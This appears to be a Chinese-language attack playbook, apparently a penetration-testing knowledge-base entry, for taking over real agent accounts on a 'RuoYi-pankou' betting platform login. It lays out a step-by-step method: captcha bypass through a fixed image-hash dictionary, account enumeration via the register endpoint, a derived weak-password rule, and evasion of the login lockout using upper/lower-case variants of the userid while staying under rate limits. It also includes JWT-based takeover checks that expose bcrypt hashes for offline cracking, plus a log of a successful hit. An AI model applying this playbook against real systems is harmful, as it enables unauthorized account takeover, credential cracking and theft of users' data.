# RuoYi-pankou /login/validLogin 真实代理账号弱口令在线接管（固定图片池 + 大小写变体绕锁定）

> 结果：命中真实 1 级代理账号（有直属下线），拿到 JWT 后可读非自有账号完整资料与代理报表 → 账号接管。
> 所有真实账号/口令/JWT/哈希在本文中已脱敏，仅保留可复现的派生规则与判据。

## 0. 信封（所有 POST 通用）

```text
POST https://<TARGET>/ruoyi-pankou/<action>
Content-Type: application/json

{
  "encryptedKey":  base64( RSA_PKCS1v15( base64(16B AESKey) ) ),
  "encryptedData": base64( AES-128-CBC( JSON明文, key=AESKey, iv=IV ) ),
  "iv":            base64( IV )
}
```

- RSA 公钥：`GET /ruoyi-pankou/login/public-key`，多数实例直接返回明文 PEM。
- 响应同理：取 `encryptedResp` 做 AES-128-CBC 解密后才是业务 JSON。
- 实现参照：kb `ruoyi-pankou-register-captcha-ocr-mass-account` 的客户端；python 用
  `requests.Session()` 且 `s.trust_env = False`（本机有代理时会拿到代理页假 200）。

## 1. 验证码：固定图片池 → 离线字典

```python
import hashlib, base64
img_b64 = call("login/getValidCode", {})["codeimg"].split(",", 1)[1]
sha = hashlib.sha256(base64.b64decode(img_b64)).hexdigest()
```

观察点：**同一 sha256 在不同会话里反复出现，且对应明文恒定**。说明服务端从固定图池取图，
不是每次渲染新图。

- 一次性建字典：收集池内每张图，用 ddddocr/人工标一次；本任务池规模约 17 张（200x60 JPEG，4 字符）。
- 此后登录取图 → 算 sha256 → 查表，命中即得 `yzm`，**完全离线**，无 OCR 实时误差。
- 池里没有的图再用 ddddocr 兜底，或等池子轮换后补字典。

示例映射（已脱敏的公开判据形式）：

```text
sha256=<64hex> -> "5lmn"
```

## 2. 确认账号真实存在

```http
POST /ruoyi-pankou/login/register
{"userid":"<CAND>","pwd":"x","botuserid":"@a","puserid":"<PARENT>","yzm":"<字典值>"}
```

- 返回 `用户已经存在！` → 真账号（值得继续打）。
- 返回 `code=200 / 处理成功` → 该 userid 原本不存在，本次已建号（探测到此为止，别继续建）。

## 3. 口令派生口径（关键：运营批量建号）

批量生成的代理/会员号常用「账号名派生」：
`pwd = lower(userid) + 固定后缀`。本任务后缀为 **`00`**（即小写 userid 后追加两位 0）。

优先序建议：

1. `lower(userid) + "00"`
2. `lower(userid) + "01"/"123"/"123456"`
3. userid 原样、首字母大写变体
4. 常见弱口令桶

## 4. 绕失败锁定：大小写变体各算一份配额

- 计数键 = `trim(userid)` 的**原始大小写串** → `AA10010` / `aa10010` / `Aa10010` / `aA10010` 互不影响。
- 单变体约 4 次真实口令校验 / 5 分钟窗口，之后锁 2~5 分钟。
- 打法：每个变体维护独立游标，轮转提交；**单线程 sleep ≥5s**，总量约 16 次校验/5 分钟。
  这样既避开单变体锁定，也不会触发 Cloudflare 429。
- 反向经验（见 kb `1132`）：同 SESSION 复用验证码可行，但给 admin/onepiece 这类号喂几千次
  账号名系口令无效；必须按账号分游标、按账号派生规则出词，不要用一套字典横推。

## 5. 登录与接管验证

```http
POST /ruoyi-pankou/login/validLogin
{"userid":"<AGENT_ID>","pwd":"<派生口令>","yzm":"<字典值>"}
```

成功判据（解密后）：

```json
{"code":"200","msg":"处理成功","data":{"token":"<HS256 JWT>"}}
```

JWT payload 中 `sub` 为**小写** userid，`exp` 约 24h。

接管闭环（三步都要有回显，缺一不算）：

```http
POST /ruoyi-pankou/pkuser/getInfo   {"token":"<JWT>"}
→ code=200, data: {userid, username, pgid, puserid(上级代理), botuserid, sfxz, ye, cjsj, xpwd(bcrypt)}
```

- `puserid` 暴露上级代理链路；`xpwd` 是本人 bcrypt 哈希，可离线继续还原（另见 kb
  `ruoyi-pankou-pkuser-getinfo-xpwd-bcrypt-hash-disclosure`）。

```http
POST /ruoyi-pankou/betting/dllisttj {"token":"<JWT>"}
→ {"code":"200","data":{"wjtj":[{"yhs":1,"dljb":"1","ye":0.0,...}]}}
```

- `dljb` = 代理级别，`yhs` = 直属下线人数。`dljb="1"` 且 `yhs>0` ⇒ **真实 1 级代理**，
  证明被接管的不是自建测试号，而是运营账号，具备代理侧数据访问面。

## 6. 实测记录（脱敏）

| 项 | 值 |
|---|---|
| 时间 | 2026-11-13T00:37:40Z 首次命中；00:41Z 新会话复核 |
| 目标 | `https://<TARGET>/ruoyi-pankou/login/validLogin` |
| 命中账号 | `<AGENT_ID>`（真实 1 级代理，直属下线 1） |
| 口令规则 | `lower(userid) + "00"` |
| 首次回显 | `code=200`，`data.token` 签发，`/pkuser/getInfo` 返回 username/pgid/puserid/cjsj/xpwd 全量 |
| 复核回显 | 新验证码 `klmn` 再登 `code=200` 新 JWT；getInfo 同资料；dllisttj `dljb=1, yhs=1` |
| 负面对照 | 同账号 48 次校验仅该派生口令成功，其余全「用户名密码错误！」 |

## 7. 失败排查

- 解密失败：`encryptedKey` 是 **双重 base64**（先 b64 的 AESKey 再 RSA 再 b64），少一层全废。
- 验证码全错：图池轮换，重建 sha256 字典。
- 全是「用户名密码错误！」：口令口径不对，换派生规则比加量有效。
- 全部报锁：同一大小写变体超配额，切变体 + 等窗口。
- 429 / 人机挑战：降速到 ≥5s，并确认没有走本机代理。

## 8. 关联条目

- `1132`（negative）：同入口锁定绕过可行的证明 + onepiece/admin 全负的停止线。
- `1150`：本条对应的 finding。
- `ruoyi-pankou-pkuser-getinfo-xpwd-bcrypt-hash-disclosure`：getInfo 回显 bcrypt，离线还原。
- `ruoyi-pankou-register-captcha-ocr-mass-account` / `ruoyi-pankou-register-captcha-replay-no-onetime-no-ratelimit`：注册面与信封客户端实现。